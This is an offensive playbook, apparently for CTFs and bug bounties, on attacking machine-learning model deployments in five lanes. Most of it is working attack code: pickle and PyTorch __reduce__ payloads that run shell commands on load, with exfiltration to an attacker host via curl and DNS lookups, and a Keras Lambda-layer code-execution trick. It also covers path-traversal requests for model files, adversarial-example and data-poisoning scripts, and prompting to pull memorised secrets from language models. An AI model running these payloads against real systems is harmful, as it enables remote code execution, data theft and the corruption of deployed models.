# ML-security exploitation playbook (attack the MODEL, not the chatbot)

For CTFs / bounties that ship or serve a machine-learning MODEL (not an LLM chatbot - that
is `ai-jailbreak-playbook.md`). Five attack lanes; route by what the app does with the
model + what file types it accepts. Pull prior art:
`prior-art-query.py --corpus ~/.parvsec/prior-art/ctf-writeups --category ai-ml --keyword "<pickle|adversarial|poisoning>"`.

---

## Recon - is this an ML-model target?
Signals: an upload that takes a model/data file (`.pkl .pt .pth .h5 .keras .pb .onnx
.joblib .npy .hdf5`); endpoints like `/predict /analyze /classify /train /retrain
/simulate /invert`; a shipped model file in the repo; ML frameworks in deps
(torch/tensorflow/keras/sklearn). Install: `ensure-tool.py fickling modelscan h5py`
(torch/tensorflow via pip only if you must run the model).

---

## Triage - route to the right lane

| You see | Lane | Section |
|---|---|---|
| Upload endpoint accepting `.pkl .pt .h5 .joblib .keras` | Deserialization RCE | 1 |
| `/predict` endpoint + target class for the flag | Adversarial example | 2 |
| `/train` or `/retrain` endpoint + data upload | Data poisoning | 3 |
| Model confidence scores / probability outputs | Model inversion / membership | 4 |
| Shipped model file / exposed `/model` path | Model extraction / theft | 5 |
| Image classifier + flag behind correct classification | Adversarial image | 2 |
| Tabular ML + decision boundary | Feature manipulation | 2 |

**Always try Lane 1 (deserialization) first** - it is the most common, highest-impact, and
fastest to verify. If the app loads a user-supplied model file, that is almost certainly
the intended solve path.

---

## Lane 1 - Insecure model DESERIALIZATION -> RCE (the #1, always try first)

If the app `torch.load` / `pickle.load` / `joblib.load` / `keras.models.load_model` a
USER-SUPPLIED file, that is code execution. Pickle/PyTorch/joblib run `__reduce__` on load.

### 1.1 Pickle / joblib RCE
```python
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ("cat /flag* > /tmp/flag_out; curl http://attacker/$(cat /tmp/flag_out)",))

with open("model.pkl", "wb") as f:
    pickle.dump(Exploit(), f)
# Upload model.pkl to the /upload or /predict endpoint
```

### 1.2 PyTorch RCE
```python
import torch, os
class Exploit:
    def __reduce__(self):
        return (os.system, ("id; cat /flag*",))

# Method 1: standalone malicious tensor
torch.save({"model": Exploit()}, "model.pt")

# Method 2: inject into existing model checkpoint
checkpoint = torch.load("legit_model.pt", weights_only=False)
checkpoint["backdoor"] = Exploit()
torch.save(checkpoint, "evil_model.pt")
```

### 1.3 Keras / TensorFlow RCE
- **Lambda layers**: `keras.layers.Lambda(lambda x: __import__('os').system('cat /flag'))`
  in a `.h5` model. Executes on `load_model()`.
- **`.keras` format**: Custom objects with `get_config()` that executes code on load.
- **SavedModel (.pb)**: TF graphs can contain `tf.py_function` nodes that execute Python.

### 1.4 ONNX
ONNX itself is safer (no `__reduce__`), but converters (`onnx2torch`, custom loaders) may
still deserialize unsafely. Check the loader code, not just the format.

### 1.5 Verification tools
```bash
# Scan a model file for dangerous deserialization
modelscan model.pkl          # reports pickle ops, torch.load sinks
fickling model.pkl --trace   # traces __reduce__ calls, shows what executes

# Confirm the sink exists in the app
grep -rn "torch.load\|pickle.load\|joblib.load\|load_model" app/
```

### 1.6 Exfiltration
Read the flag via:
- The app's own response (if `os.system` output is captured)
- The app's file serving (`/uploads/`, `/static/`, `/tmp/`)
- Out-of-band callback (`curl attacker/$(cat /flag*)`)
- Write to a file the app serves: `os.system("cp /flag /app/static/flag.txt")`
- DNS exfiltration: `os.system("nslookup $(cat /flag).attacker.com")`

---

## Lane 2 - ADVERSARIAL example (make the model misclassify)

Goal: perturb an input so the model outputs the target class that unlocks the flag.

### 2.1 White-box (you have the model / weights)

**FGSM** (Fast Gradient Sign Method) - one step, fast, often sufficient:
```python
import torch
import torch.nn.functional as F

model.eval()
x = image_tensor.clone().requires_grad_(True)
output = model(x)
loss = F.cross_entropy(output, torch.tensor([target_class]))
loss.backward()
# Perturb in the direction that INCREASES loss for current class
x_adv = x - epsilon * x.grad.sign()  # targeted: subtract (toward target)
x_adv = torch.clamp(x_adv, 0, 1)
```

**PGD** (Projected Gradient Descent) - iterative, stronger:
```python
x_adv = x.clone()
for i in range(num_steps):
    x_adv.requires_grad_(True)
    output = model(x_adv)
    loss = F.cross_entropy(output, torch.tensor([target_class]))
    loss.backward()
    x_adv = x_adv - step_size * x_adv.grad.sign()
    # Project back into epsilon-ball around original
    delta = torch.clamp(x_adv - x, -epsilon, epsilon)
    x_adv = torch.clamp(x + delta, 0, 1).detach()
```

**C&W** (Carlini-Wagner) - optimization-based, high success, slow:
```python
from art.attacks.evasion import CarliniL2Method
attack = CarliniL2Method(classifier, targeted=True, max_iter=100)
x_adv = attack.generate(x, y=target_class)
```

**Framework won't import?** (e.g. TensorFlow on Python 3.13 -> `mutex lock failed`):
- **Reimplement in torch from raw weights**: read `.h5` with `h5py`, reconstruct layers
  manually in PyTorch, verify with a test input, then differentiate.
- **Use the challenge's own Docker image**: `docker compose up`, then exploit from
  inside/against it.

### 2.2 Black-box (only a `/predict` API)

**Transfer attack**: Train a surrogate model on query results, generate adversarial
examples on the surrogate, submit to the real model. Works because adversarial examples
transfer across architectures.

**Boundary attack / HopSkipJump**: Start from a sample of the target class, gradually
reduce perturbation while staying on the target side of the decision boundary. Needs only
hard labels (no probabilities).

```python
from art.attacks.evasion import HopSkipJump
attack = HopSkipJump(classifier, targeted=True, max_iter=50)
x_adv = attack.generate(x, y=target_class)
```

**Score-based**: If you get probability outputs, use them to estimate gradients numerically
(finite differences on each pixel/feature). Slower but works without a surrogate.

### 2.3 Tabular / feature-based models
For non-image models (fraud detection, classification trees):
- Identify the decision boundary by querying with varied features
- Flip the minimum number of features to cross the boundary
- For tree-based models: enumerate paths to target leaf, find minimum feature changes

---

## Lane 3 - Data POISONING / backdoor

If you can upload TRAINING data and trigger a retrain (`/train`, `/retrain`), inject
targeted samples to corrupt the model.

### 3.1 Label flipping
Upload samples with wrong labels. After retrain, the model misclassifies your target.
```python
import numpy as np
# Create poisoned training data: class 2 labeled as class 7
poisoned_data = np.copy(clean_data[clean_data[:, -1] == 2])
poisoned_data[:, -1] = 7  # flip labels
np.save("poisoned_train.npy", np.vstack([clean_data, poisoned_data]))
```

### 3.2 Backdoor trigger
Insert a trigger pattern (e.g. a 3x3 white patch in corner) in training images labeled as
the target class. After retrain, any image with the trigger is classified as the target.
```python
# Add trigger patch to images
for img in poisoned_images:
    img[0:3, 0:3] = 255  # white patch in top-left corner
    label = target_class
```

### 3.3 Clean-label poisoning
More subtle: modify training samples in the TARGET class so they cluster near the source
class in feature space. No label changes needed. Harder to detect.

---

## Lane 4 - Model INVERSION / MEMBERSHIP inference

### 4.1 Model inversion
Reconstruct training data (e.g. a face, a document) from model outputs. Optimize an input
to maximize a class confidence:
```python
# Gradient ascent to reconstruct class representative
x = torch.randn(1, 3, 224, 224, requires_grad=True)
optimizer = torch.optim.Adam([x], lr=0.01)
for _ in range(1000):
    output = model(x)
    loss = -output[0, target_class]  # maximize target class prob
    loss.backward()
    optimizer.step()
    x.data.clamp_(0, 1)
# x now approximates a training sample of target_class
```

### 4.2 Membership inference
Determine whether a specific sample was in the training set. Threshold on loss/confidence:
training samples have lower loss (higher confidence) than unseen samples.
```python
# Simple threshold attack
output = model(sample)
confidence = output.softmax(dim=1).max().item()
loss = F.cross_entropy(output, true_label).item()
is_member = loss < threshold  # training samples have lower loss
```

### 4.3 Training data extraction
For language models: prefix prompting to trigger memorized sequences.
```python
# Generate completions for known prefixes
prefix = "The secret key is: "
completions = model.generate(prefix, num_return_sequences=100, temperature=1.0)
# Filter for high-confidence, consistent completions
```

---

## Lane 5 - Model EXTRACTION / theft

### 5.1 Direct file access
Check for exposed model files before doing anything complex:
```bash
# Common paths
curl -s $URL/model.pkl
curl -s $URL/static/model.pt
curl -s $URL/uploads/model.h5
curl -s $URL/.model
curl -s $URL/api/model/download
# Path traversal
curl -s "$URL/predict?model=../../../app/model.pkl"
```

### 5.2 Query-based extraction
Query `/predict` many times to train a clone (functionally equivalent model):
```python
# Generate diverse inputs, query the target, train a surrogate
import numpy as np
X_query = np.random.randn(10000, input_dim)
y_query = [query_api(x) for x in X_query]
surrogate.fit(X_query, y_query)
# Surrogate now mimics the target model
```

### 5.3 Weights from API responses
Some APIs leak model architecture or weights in error messages, debug endpoints, or
verbose responses. Check `/debug`, `/info`, `/health`, response headers.

---

## Runtime gotchas (validated)
- TensorFlow/Keras frequently won't import on bleeding-edge Python (e.g. 3.13 ->
  `mutex lock failed`). Two workarounds: (a) reimplement the model in torch from raw h5
  weights; (b) use the CHALLENGE'S OWN Docker image as the ML runtime (`docker compose up`
  then exploit from inside/against it).
- `torch.load` with `weights_only=True` (default in torch >=2.6) blocks `__reduce__`
  exploits. Check the app's torch version and whether it explicitly sets `weights_only=False`.
- `fickling` and `modelscan` are your verification tools - scan BEFORE hand-crafting.
- Some CTFs serve the model over gRPC or a custom protocol - check for proto definitions.
- Refs for classes/mitigations: OWASP ML Top-10, MITRE ATLAS.

---

## Tools reference

| Tool | What it does | Install |
|---|---|---|
| fickling | Pickle analysis / injection / tracing | `pip install fickling` |
| modelscan | Scan model files for deserialization sinks | `pip install modelscan` |
| ART (adversarial-robustness-toolbox) | FGSM, PGD, C&W, HopSkipJump, all attacks | `pip install adversarial-robustness-toolbox` |
| foolbox | Adversarial examples (cleaner API than ART) | `pip install foolbox` |
| h5py | Read raw HDF5 / Keras weights for reimplementation | `pip install h5py` |
| CleverHans | Adversarial attacks (TF/JAX) | `pip install cleverhans` |

---

## Discipline
Recon the model I/O first; try Lane 1 (deserialization RCE) before anything heavy - it is
the most common and the highest-impact. Reimplement-in-torch or use-the-challenge-Docker
when a framework won't load. Check `weights_only` before assuming `torch.load` is
exploitable. Record the lane + technique with `ctf-learn record-lesson --category ai-ml`.
